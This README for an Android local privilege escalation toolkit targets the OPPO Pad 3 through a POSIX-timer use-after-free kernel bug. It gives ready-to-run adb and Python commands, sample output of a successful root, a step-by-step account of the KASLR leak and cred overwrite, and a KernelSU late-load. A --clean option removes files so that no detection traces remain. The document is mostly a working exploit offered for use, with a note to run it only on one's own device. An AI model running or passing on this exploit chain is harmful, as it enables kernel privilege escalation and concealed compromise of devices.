# CVE-2026-98260 · OPPO Pad 3（OPD2405）

![proof](proof/proof.png)

*上图：目标设备上到达的最终状态参考 —— ReSukiSU 显示 **LKM · 越狱模式**，SELinux 仍为「强制执行」。*

针对 **OPPO Pad 3（OPD2405 / OP6159L1，Android 16，KMI `6.1.157-android14-11`）** 的
临时 root 工具链：`adb shell`（uid 2000）→ 一次内核 cred 写入拿到 uid 0，可选再 late-load
KernelSU 得到 `u:r:ksu:s0` 的常驻会话。

**不解锁 Bootloader、不刷 boot 镜像；重启即失效。**

---

## 已验证环境

| 项目 | 值 |
|---|---|
| 设备 | OPPO Pad 3（`OPD2405` / `OP6159L1`） |
| 系统 | Android 16 / SDK 36 |
| 内核 | `6.1.157-android14-11-o-***`（GKI，aarch64，page 4096） |
| 起始身份 | `adb shell`，`uid=2000`，`u:r:shell:s0`，`groups` 含 `readtracefs(3012)` |
| slab | `cred_jar=192` `task_struct=4800` `posix_timers_cache=264` |
| tracefs | `rw,seclabel,relatime,gid=3012`，`rss_stat/trigger` 可写 |
| 管理器 | ReSukiSU（`com.resukisu.resukisu`）v4.2.0-rc3 |

---

## 状态

| 能力 | 命令 | 结果 |
|---|---|---|
| 一次性 real cred root | `sh cve98260.sh root`（=`timer` 无参） | ✅ 实测 `uid=0 … u:r:shell:s0` + `ROOT_SHELL_OK` |
| 只读侦察（不写内核） | `recon probe / ids / leak / prep` | ✅ 全部实测 |
| KernelSU late-load | `sh cve98260.sh fake` | ✅ 实测 `late-load rc=0` / `KSU_LOADED` / `su -c id` → `u:r:ksu:s0`（成功也必 park，重启即清） |

`root` 实测节选：

```
[+] plant1 V=0xffffff81… A=0xffffff81… slide=0x2ea5c00000 slab_own=31/32
[+] plant1 free_seen=0 burst hit=1 after 16ms
[+] plant1 write mode=zero target=0xffffff80…
[+] cred writes landed, waking child
[child] setuid(0)=0 errno=0 resuid=0/0/2000
uid=0(root) gid=0(root) … context=u:r:shell:s0
u:r:shell:s0 ROOT_SHELL_OK
```

`fake` 实测节选（`late-load` 成功后模块 `Live`，`su` 落入 `u:r:ksu:s0`）：

```
[+] cred writes landed, waking child
[child] woke uid=0 euid=0
[fake] child uid=0 euid=0; forking worker
[ksu] start uid=0 selinux=Permissive
[ksu] ksud=…/com.resukisu.resukisu…/lib/arm64/libksud.so version=ksud 4.2.0-rc3 (uapi: 4)
[ksu] late-load rc=0
KSU_LOADED
[+] child exit status=0

$ grep -i kernelsu /proc/modules
kernelsu 249856 1 - Live …
$ su -c id
uid=0(root) gid=0(root) groups=0(root) context=u:r:ksu:s0
$ getenforce
Enforcing
```

`fake` 成功时同样以 `parking without reap` 结尾——伪造 cred 页不回收，属设计；此时模块已生效，
用完重启即可清干净。

`fake` 失败时的行为（**这是设计，不是 bug**）：

```
[-] stage fake_uid failed
[!] fake uid fix failed -- parking without reap (zombie held)
[i] terminal signals ignored; safe to close this terminal now
```

失败即 **parked**（不回收未受控的 timer 节点，回收会 panic），只能重启后再试。

---

## 一键启动

### sh 版（设备侧，最短路径）

```sh
adb push timer cve98260.sh /data/local/tmp/
adb shell 'cd /data/local/tmp && chmod 755 timer cve98260.sh && sh cve98260.sh root'
```

`fake`（KernelSU late-load）：

```sh
adb shell 'cd /data/local/tmp && sh cve98260.sh fake'
```

跑完手动清场：

```sh
adb shell 'rm -f /data/local/tmp/{timer,cve98260.sh,ksu_stage.sh,cve98260.log,cve98260.run.log}'
```

### py 版（主机侧，自动推 + 自动清 + 自动重试）

```powershell
python cve98260.py root
python cve98260.py fake
python cve98260.py fake --retry 3 --reboot-on-fail --clean
```

`--clean` 会在结束时删掉推上去的 `timer`、`cve98260.sh`、`ksu_stage.sh` 与日志
（连跑时每轮失败重启前也会清一次），设备上不留检测特征。

### 常用参数

| 参数 | 说明 |
|---|---|
| `--serial S` | 指定设备（USB 序列号或 `IP:5555`） |
| `--adb PATH` | 指定 adb（缺省自动找 PATH / ANDROID_HOME / platform-tools） |
| `--retry N` | 整轮重试次数（默认 1） |
| `--reboot-on-fail` | 输了自动 `reboot` + 等 `boot_completed` + 重来 |
| `--clean` | 结束（含每轮失败）后删除推送的文件与日志 |
| `--timeout S` | 单轮上限（默认 1800 s） |
| `--dry-run` | 只做 preflight，不推送不执行 |

多设备时弹出方向键选择器（`↑/↓` 或 `k/j`，`Enter` 确认，`q` 退出）；非 TTY 退化为编号选择。

### 只读侦察（不写内核内存，可反复跑）

```sh
adb push recon /data/local/tmp/recon
adb shell /data/local/tmp/recon probe
adb shell /data/local/tmp/recon ids
adb shell /data/local/tmp/recon leak 8
adb shell /data/local/tmp/recon prep 4096 20000
```

---

## 仓库结构

```
timer               上游源码编译出的 exploit（aarch64 静态 ELF）
third_party/timer.c 上游源码（MIT，见 third_party/NOTICE.md）
third_party/LICENSE third_party/LICENSE-PREBUILT
recon               【本仓库自写】只读侦察工具（probe/ids/leak/prep）
recon.c
cve98260.sh         设备侧包装（内核/slab/tracefs 检查 + 模式分发）
cve98260.py         主机侧编排（多设备方向键选择器 / preflight / push / 流式输出）
proof/proof.png     目标状态参考（LKM 越狱模式）
```

---

## 来源与许可

`timer` / `third_party/timer.c` **不是本仓库作者所写**，按 **MIT** 使用：

| 来源 | 说明 |
|---|---|
| [`cuteaplane/CVE-2026-98260-for-OPD2501`](https://github.com/cuteaplane/CVE-2026-98260-for-OPD2501) | 直接来源（同 KMI 移植） |
| [`zjns/CVE-2026-98260`](https://github.com/zjns/CVE-2026-98260) | 上游原始移植（`adapt-6.1.157-findx7`） |
| [`woshigenm/CVE-2026-98260`](https://github.com/woshigenm/CVE-2026-98260) | 另致谢 |

版权：© 2026 @zjns and contributors / @woshigenm / cuteaplane。
本仓库**未修改**其源码，仅用 NDK r28c 自行编译；未再分发其预编译二进制。
`LICENSE-PREBUILT` 中的「禁止倒卖 / 禁止付费服务」等条款针对其预编译件，这里保留以示尊重。

`recon.c`、`cve98260.sh`、`cve98260.py`、README 为本仓库作者自写。

---

## 原理（据上游说明 + 本机观测整理）

1. **成因**：`execve()` 的 `de_thread()` 之后 POSIX CPU timer 没有被立即清理
   （上游修复：`exec: Cleanup POSIX timers right after de_thread()`，`acb03d38…`）。
   `posix_timers_cache`（264B）中的对象可能"仍被引用即被释放"。
2. **撑开窗口**：`timer` 在目标进程里预填 4096 个 `CLOCK_THREAD_CPUTIME_ID` timer，
   其中一个用 `SIGEV_SIGNAL(SIGRTMIN)` + 3600s dormant；同时用 20k~50k 个 VMA 抖动，
   并用 killer 线程在 `exec` 处反复 `tgkill` 让 `de_thread()` 与定时器销毁交错。
3. **泄漏与定位**：通过 `rss_stat/trigger` 的 `enable_event:` 打开 `kmem` 事件
   （`events/*/enable` 是 `root:readtracefs 0640`，shell 写不了），读
   `per_cpu/cpuN/trace_pipe_raw`（shell 在 `readtracefs` 组，可读）取真实内核指针，
   算 KASLR slide 与 `cred` 地址。文本 `trace` 里指针是被哈希的，不能用。
4. **写入**：把伪造 cred 放进刚释放的 264B 对象，一次零写命中 `cred+0x4`（`uid/gid`），
   子进程 `setresgid(0)` + `setuid(0)` 后 `execve("/system/bin/sh")`；
   域仍是 `u:r:shell:s0`（临时 root，重启失效）。
5. **fake**：把 `task->cred` 指向伪造的全能力 cred，子进程 fork 出 worker 执行
   `ksu_stage.sh` → `ksud late-load` → 加载 ReSukiSU 的 `android14-6.1` 模块，
   之后 `su` 域为 `u:r:ksu:s0`。

`recon` 覆盖第 3 步的"读"这一半，且完全不写内核内存，可安全反复运行。

---

## 使用

见上方 **一键启动**。补充：`python cve98260.py --list` 列出设备，`--dry-run` 只做 preflight。

---

## 风险

- 内核 exploit：时序不对会 park，极端情况 panic / 重启；**只在自有设备上使用**。
- `fake` 失败后请**重启**，不要 kill parked 进程（会留下不可控节点）。
- 重启后 root / KSU 全部消失，需要重跑；这是没有解锁 Bootloader 的必然结果。
- 遵循上游意图：禁止倒卖、禁止付费服务、禁止用于非单机游戏作弊。
- MIT：按"原样"提供，作者不承担担保与责任。
